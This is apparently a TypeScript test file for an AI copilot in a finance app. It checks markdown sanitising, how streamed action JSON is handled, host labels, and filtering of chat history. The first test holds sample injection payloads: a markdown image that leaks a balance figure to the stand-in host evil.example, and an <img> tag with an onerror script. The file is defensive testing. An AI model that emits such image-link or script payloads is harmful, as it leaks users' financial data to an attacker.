import { expect, test } from 'bun:test';
import {
  formatCopilotHost,
  isLoopbackUrl,
  renderCopilotMarkdown,
  stripUnclosedActionFence,
} from './markdown';
import { buildCopilotHistory, type CopilotMessage } from './store';

test('renderCopilotMarkdown strips markdown and raw HTML images without executing markup', () => {
  const html = renderCopilotMarkdown(
    '**Safe.** ![leak](https://evil.example/?b=12000) <img src="https://evil.example/pixel.png" onerror="alert(1)"> [Docs](https://xln.finance/docs)',
  );
  expect(html).toContain('Safe.');
  expect(html).not.toContain('![leak]');
  expect(html).not.toContain('b=12000');
  expect(html).not.toContain('<img');
  expect(html).toContain('&lt;img');
});

test('stripUnclosedActionFence hides streaming raw action JSON until fence closes', () => {
  const partial = 'Try clicking Pay.\n```xln-action\n{"type":"highlight","target":"home-pay"';
  expect(stripUnclosedActionFence(partial)).toBe('Try clicking Pay.');
  expect(renderCopilotMarkdown(partial, true)).not.toContain('home-pay');

  const closed = `${partial}\n\`\`\`\nDone.`;
  expect(stripUnclosedActionFence(closed)).toBe(closed);

  const closedThenUnclosed = `${closed}\n\`\`\`XLN-ACTION\n{"type":"draft_tx","kind":"pay"`;
  expect(stripUnclosedActionFence(closedThenUnclosed)).toBe(closed);
  expect(renderCopilotMarkdown(closedThenUnclosed, true)).not.toContain('draft_tx');
});

test('isLoopbackUrl and formatCopilotHost report honest destination hosts', () => {
  expect(isLoopbackUrl('http://localhost:8080')).toBe(true);
  expect(isLoopbackUrl('http://127.0.0.1:11434/v1')).toBe(true);
  expect(isLoopbackUrl('https://xln.finance')).toBe(false);

  expect(formatCopilotHost({ kind: 'xln-default' }, 'http://localhost:8080')).toBe('this computer');
  expect(formatCopilotHost({ kind: 'xln-default' }, 'https://xln.finance')).toBe('xln.finance');
  expect(
    formatCopilotHost(
      { kind: 'openai-compatible', baseUrl: 'https://api.example.com/v1', defaultModel: 'm' },
      'https://xln.finance',
    ),
  ).toBe('api.example.com');
  expect(
    formatCopilotHost(
      { kind: 'openai-compatible', baseUrl: 'http://127.0.0.1:11434/v1', defaultModel: 'm' },
      'https://xln.finance',
    ),
  ).toBe('this computer');
});

test('buildCopilotHistory excludes live wallet turns for docs-only requests', () => {
  const messages: readonly CopilotMessage[] = [
    { id: '1', role: 'user', content: 'What is collateral?', createdAt: 1 },
    { id: '2', role: 'assistant', content: 'Collateral backs obligations.', createdAt: 2 },
    { id: '3', role: 'user', content: 'Summarize my balance', createdAt: 3, live: true },
    { id: '4', role: 'assistant', content: 'You hold $12,000.', createdAt: 4, live: true },
    { id: '5', role: 'assistant', content: 'Partial', createdAt: 5, error: 'Stopped.' },
  ];

  expect(buildCopilotHistory(messages, false)).toEqual([
    { role: 'user', content: 'What is collateral?' },
    { role: 'assistant', content: 'Collateral backs obligations.' },
  ]);
  expect(buildCopilotHistory(messages, true)).toEqual([
    { role: 'user', content: 'What is collateral?' },
    { role: 'assistant', content: 'Collateral backs obligations.' },
    { role: 'user', content: 'Summarize my balance' },
    { role: 'assistant', content: 'You hold $12,000.' },
  ]);
});
